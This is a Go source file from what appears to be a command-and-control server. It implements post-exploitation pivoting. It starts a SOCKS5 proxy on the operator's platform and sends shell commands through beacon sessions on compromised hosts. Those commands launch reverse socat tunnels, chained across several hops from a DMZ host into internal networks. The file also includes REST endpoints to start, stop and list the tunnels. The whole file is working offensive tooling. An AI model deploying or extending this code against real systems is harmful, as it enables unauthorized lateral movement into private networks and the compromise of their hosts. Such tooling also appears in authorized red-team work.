package server

// c2_tunnel.go — C2 internal-network pivoting (SOCKS5 tunnel + multi-hop chained
// forwarding):
//   Approach: the server (platform VM) starts a SOCKS5 proxy -> the target host
//   execs a reverse socat/chisel; the client connects to SOCKS5 and traffic enters
//   the internal network through the target host (single or multi hop)
//
//   POST /api/tools/c2/tunnel/start   start the tunnel (server-side SOCKS5 + target-side reverse)
//   POST /api/tools/c2/tunnel/stop    stop
//   GET  /api/tools/c2/tunnel/status  status (SOCKS port / active tunnels / chains)
//   GET  /api/tools/c2/tunnel/chains  multi-hop chain list
//
// Multi-hop internal network scenario:
//   Hop 1: beacon A (DMZ) -> platform SOCKS5
//   Hop 2: beacon B (internal net 1) -> reached through A's tunnel
//   Hop 3: beacon C (internal net 2) -> reached through the chained A->B tunnel
//   The front end visualises the chain topology

import (
	"encoding/json"
	"fmt"
	"net"
	"net/http"
	"os"
	"os/exec"
	"strings"
	"sync"
	"time"
)

// TunnelState is the global tunnel state.
type TunnelState struct {
	mu sync.Mutex
	// SOCKS5 server
	SocksPort    int  `json:"socks_port"`
	SocksPID     int  `json:"socks_pid"`
	SocksRunning bool `json:"socks_running"`
	// Active tunnels (one per beacon)
	Tunnels []TunnelEntry `json:"tunnels"`
}

// TunnelEntry is one tunnel (reversed from a beacon to the platform).
type TunnelEntry struct {
	SessionID  string   `json:"session_id"`
	Hostname   string   `json:"hostname"`
	InternalIP string   `json:"internal_ip"`
	RemotePort int      `json:"remote_port"` // socat listen port on the target host
	Status     string   `json:"status"`      // connecting / active / failed
	Chain      []string `json:"chain"`       // chain path (more than one entry when multi-hop)
	CreatedAt  string   `json:"created_at"`
}

var tunnelState = &TunnelState{SocksPort: 11080}

// ---- SOCKS5 server (platform side) ----

// c2SocksStart starts the SOCKS5 proxy (using gost or the small built-in implementation).
// Built-in implementation: TCP forwarding to the target host's socat (not the full
// SOCKS5 protocol, simplified to port forwarding).
// For full SOCKS5 use gost: gost -L socks5://:11080
func (s *Server) c2SocksStart(port int) error {
	tunnelState.mu.Lock()
	defer tunnelState.mu.Unlock()
	if tunnelState.SocksRunning {
		return nil // already running
	}
	// Try gost first (most complete)
	if _, err := exec.LookPath("gost"); err == nil {
		cmd := exec.Command("gost", "-L", fmt.Sprintf("socks5://:%d", port))
		cmd.Stdout = nil
		cmd.Stderr = nil
		if err := cmd.Start(); err != nil {
			return fmt.Errorf("gost failed to start: %w", err)
		}
		tunnelState.SocksPID = cmd.Process.Pid
		tunnelState.SocksRunning = true
		tunnelState.SocksPort = port
		return nil
	}
	// Fallback: use socat for port forwarding (sufficient for single-hop scenarios)
	if _, err := exec.LookPath("socat"); err == nil {
		// socat listens on the SOCKS port and forwards to the first active tunnel's target port
		if len(tunnelState.Tunnels) == 0 {
			return fmt.Errorf("no active tunnels — first send a reverse command to the beacon")
		}
		target := fmt.Sprintf("TCP:127.0.0.1:%d", tunnelState.Tunnels[0].RemotePort)
		cmd := exec.Command("socat", fmt.Sprintf("TCP-LISTEN:%d,fork,reuseaddr", port), target)
		cmd.Stdout = nil
		cmd.Stderr = nil
		if err := cmd.Start(); err != nil {
			return fmt.Errorf("socat failed to start: %w", err)
		}
		tunnelState.SocksPID = cmd.Process.Pid
		tunnelState.SocksRunning = true
		tunnelState.SocksPort = port
		return nil
	}
	return fmt.Errorf("neither gost nor socat is installed (apt install gost or socat)")
}

// c2SocksStop stops SOCKS5.
func c2SocksStop() {
	tunnelState.mu.Lock()
	defer tunnelState.mu.Unlock()
	if tunnelState.SocksPID > 0 {
		if p, err := os.FindProcess(tunnelState.SocksPID); err == nil {
			_ = p.Kill()
		}
	}
	tunnelState.SocksRunning = false
	tunnelState.SocksPID = 0
}

// ---- Target-side reverse ----

// c2TunnelDeploy sends a reverse command to the beacon (socat port forwarding back to the platform).
func (s *Server) c2TunnelDeploy(r *http.Request, sessionID, hostname, internalIP string, remotePort int, parentChain []string) error {
	// Platform IP (the beacon connects back to the target)
	platformIP := "127.0.0.1" // same-host scenario; across hosts take the request Host
	if host, _, err := net.SplitHostPort(r.RemoteAddr); err == nil {
		// Take this machine's non-loopback IP
		if addrs, err := net.InterfaceAddrs(); err == nil {
			for _, addr := range addrs {
				if ipnet, ok := addr.(*net.IPNet); ok && !ipnet.IP.IsLoopback() && ipnet.IP.To4() != nil {
					platformIP = ipnet.IP.String()
					break
				}
			}
		}
		_ = host
	}

	// Target-side command: socat TCP-LISTEN:remotePort,fork,reuseaddr TCP:platformIP:socksPort
	// So a client connecting to platformIP:socksPort -> socat forwards to remotePort -> target socat -> internal network
	cmd := fmt.Sprintf("which socat >/dev/null 2>&1 && (socat TCP-LISTEN:%d,fork,reuseaddr TCP:%s:%d &>/dev/null & echo TUNNEL-OK) || echo NO-SOCAT",
		remotePort, platformIP, tunnelState.SocksPort)

	result, err := s.c2ExecAndWait(r, sessionID, cmd)
	if err != nil {
		return fmt.Errorf("execution failed: %w", err)
	}
	if !strings.Contains(result, "TUNNEL-OK") {
		if strings.Contains(result, "NO-SOCAT") {
			return fmt.Errorf("socat is not installed on the target host (apt install socat / yum install socat)")
		}
		return fmt.Errorf("tunnel setup failed: %s", truncateStr(result, 200))
	}

	// Record the tunnel
	chain := append(parentChain, hostname)
	tunnelState.mu.Lock()
	tunnelState.Tunnels = append(tunnelState.Tunnels, TunnelEntry{
		SessionID:  sessionID,
		Hostname:   hostname,
		InternalIP: internalIP,
		RemotePort: remotePort,
		Status:     "active",
		Chain:      chain,
		CreatedAt:  time.Now().Format("15:04:05"),
	})
	tunnelState.mu.Unlock()
	return nil
}

// ---- REST API ----

// POST /api/tools/c2/tunnel/start — start a tunnel.
func (s *Server) c2TunnelStart(w http.ResponseWriter, r *http.Request) {
	var b struct {
		SessionID   string   `json:"session_id"`
		Hostname    string   `json:"hostname"`
		InternalIP  string   `json:"internal_ip"`
		SocksPort   int      `json:"socks_port"`   // optional, defaults to 11080
		ParentChain []string `json:"parent_chain"` // multi-hop: the parent chain
	}
	if err := json.NewDecoder(r.Body).Decode(&b); err != nil || b.SessionID == "" {
		writeErr(w, 400, "session_id is required")
		return
	}
	if b.SocksPort <= 0 {
		b.SocksPort = 11080
	}
	remotePort := 13300 + len(tunnelState.Tunnels)*10 // target-side socat port

	// 1) First deploy socat to the target (so the target side is ready)
	if err := s.c2TunnelDeploy(r, b.SessionID, b.Hostname, b.InternalIP, remotePort, b.ParentChain); err != nil {
		writeErr(w, 502, "target-side tunnel failed: "+err.Error())
		return
	}

	// 2) Then start the platform-side SOCKS5 (socat needs a tunnel to exist before it can pick a forward target)
	if !tunnelState.SocksRunning {
		if err := s.c2SocksStart(b.SocksPort); err != nil {
			// SOCKS5 failed but the target side is already deployed — suggest running gost manually
			writeJSON(w, 200, map[string]any{"data": map[string]any{
				"socks_running": false,
				"remote_port":   remotePort,
				"tunnels":       tunnelState.Tunnels,
				"message":       fmt.Sprintf("target-side socat :%d is deployed. SOCKS5 failed to start (%s) — run manually: gost -L socks5://:%d", remotePort, err.Error(), b.SocksPort),
			}})
			return
		}
	}

	s.c2Audit(b.SessionID, b.Hostname, "tunnel_start", fmt.Sprintf("socks:%d remote:%d", b.SocksPort, remotePort))

	tunnelState.mu.Lock()
	defer tunnelState.mu.Unlock()
	writeJSON(w, 200, map[string]any{"data": map[string]any{
		"socks_port":    tunnelState.SocksPort,
		"socks_running": tunnelState.SocksRunning,
		"remote_port":   remotePort,
		"tunnels":       tunnelState.Tunnels,
		"message": fmt.Sprintf("SOCKS5 :%d is up and target-side socat :%d is deployed — point a browser/proxy tool at 127.0.0.1:%d to pivot into the internal network",
			tunnelState.SocksPort, remotePort, tunnelState.SocksPort),
	}})
}

// POST /api/tools/c2/tunnel/stop — stop everything.
func (s *Server) c2TunnelStop(w http.ResponseWriter, r *http.Request) {
	// Kill the target-side socat
	for _, t := range tunnelState.Tunnels {
		if t.Status == "active" {
			_, _ = s.c2ExecAndWait(r, t.SessionID, fmt.Sprintf("pkill -f 'TCP-LISTEN:%d' 2>/dev/null; echo CLEANED", t.RemotePort))
			s.c2Audit(t.SessionID, t.Hostname, "tunnel_stop", "")
		}
	}
	c2SocksStop()
	tunnelState.Tunnels = nil
	writeJSON(w, 200, map[string]any{"ok": true, "message": "all tunnels stopped"})
}

// GET /api/tools/c2/tunnel/status — status.
func (s *Server) c2TunnelStatus(w http.ResponseWriter, r *http.Request) {
	tunnelState.mu.Lock()
	defer tunnelState.mu.Unlock()
	writeJSON(w, 200, map[string]any{"data": tunnelState})
}

// GET /api/tools/c2/tunnel/chains — multi-hop chain topology.
func (s *Server) c2TunnelChains(w http.ResponseWriter, r *http.Request) {
	tunnelState.mu.Lock()
	defer tunnelState.mu.Unlock()
	// Sort by chain depth
	chains := make([]TunnelEntry, len(tunnelState.Tunnels))
	copy(chains, tunnelState.Tunnels)
	writeJSON(w, 200, map[string]any{"data": chains})
}
